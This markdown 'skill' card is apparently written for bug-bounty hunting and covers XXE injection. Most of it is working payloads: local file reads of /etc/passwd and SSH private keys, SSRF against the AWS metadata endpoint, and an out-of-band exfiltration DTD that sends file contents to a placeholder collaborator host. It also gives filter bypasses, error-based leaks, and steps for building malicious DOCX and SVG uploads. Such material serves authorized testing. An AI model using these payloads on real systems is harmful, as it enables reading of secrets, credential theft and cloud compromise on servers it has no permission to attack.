# Skill: XXE (XML External Entity Injection)

## Why It Pays
XXE can lead to:
- Local file read (/etc/passwd, app config, AWS credentials, source code)
- SSRF via XML (pivot to internal network)
- RCE in rare cases (via PHP expect://, or combined with other vulns)
- Port scanning of internal network

Most programs: High ($1k-$5k), Critical if cloud credentials or RCE achieved.

## Where to Hunt XXE

### Direct XML Input
```bash
# Any endpoint that accepts XML
Content-Type: application/xml
Content-Type: text/xml
Content-Type: application/soap+xml

# Common features
- SOAP web services
- XML-based API endpoints
- Configuration file imports
- SVG file upload
- DOCX/XLSX/PPTX upload (they're ZIP with XML inside)
- RSS/Atom feed parsers
- XML import in CMS
```

### File Upload XXE
```bash
# DOCX/XLSX/PPTX are ZIP files containing XML
# Inject XXE into word/document.xml or xl/worksheets/sheet1.xml

mkdir -p docx_xxe
cd docx_xxe
unzip original.docx
# Edit word/document.xml:
# Add DTD declaration at the top after <?xml version="1.0"?>
# <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
# Use &xxe; somewhere in the document
zip -r malicious.docx .

# SVG (upload as avatar, image)
<svg xmlns="http://www.w3.org/2000/svg">
  <!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
  <text>&xxe;</text>
</svg>
```

## Basic Payloads

### File Read
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>
```

### SSRF via XXE
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root><data>&xxe;</data></root>
```

### Blind XXE (Out-of-Band)
```xml
<!-- When nothing is reflected in response -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://COLLABORATOR.oast.fun/evil.dtd">
  %xxe;
]>
<root><data>test</data></root>
```

Your evil.dtd hosted at COLLABORATOR.oast.fun:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://COLLABORATOR.oast.fun/?d=%file;'>">
%eval;
%exfil;
```

### Interesting Files to Read
```bash
# Linux
file:///etc/passwd
file:///etc/hosts
file:///etc/shadow          # If running as root
file:///proc/self/environ   # Environment variables (often has secrets)
file:///proc/self/cmdline
file:///proc/self/cwd/      # App working directory

# AWS
file:///proc/self/environ   # Often has AWS_* env vars
http://169.254.169.254/latest/meta-data/iam/security-credentials/

# App config (guess based on tech stack)
file:///var/www/html/config.php
file:///var/www/html/.env
file:///app/config/database.yml
file:///home/ubuntu/.ssh/id_rsa
file:///root/.ssh/id_rsa

# Windows
file:///C:/Windows/win.ini
file:///C:/inetpub/wwwroot/web.config
file:///C:/Windows/System32/drivers/etc/hosts
```

## Bypass Techniques

### When SYSTEM is blocked
```xml
<!-- PUBLIC identifier -->
<!DOCTYPE foo [<!ENTITY xxe PUBLIC "any" "file:///etc/passwd">]>

<!-- Parameter entities -->
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]>

<!-- Nested DTD -->
<!DOCTYPE foo [
  <!ENTITY % a "file">
  <!ENTITY % b "///etc/passwd">
  <!ENTITY xxe SYSTEM "%a;%b;">
]>
```

### Encoding Bypass
```xml
<!-- UTF-16 encoding -->
<?xml version="1.0" encoding="UTF-16"?>
```

### Error-Based XXE (when OOB is blocked)
```xml
<!-- Trigger a parsing error that leaks file content in error message -->
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %error;
]>
```

## Impact Statement Template
> "An attacker can read arbitrary files from the server by injecting a malicious
> XML payload into [endpoint/feature]. We successfully retrieved /etc/passwd 
> [and AWS IAM credentials from the metadata service], confirming the ability
> to access sensitive server files and potentially pivot to full cloud compromise."
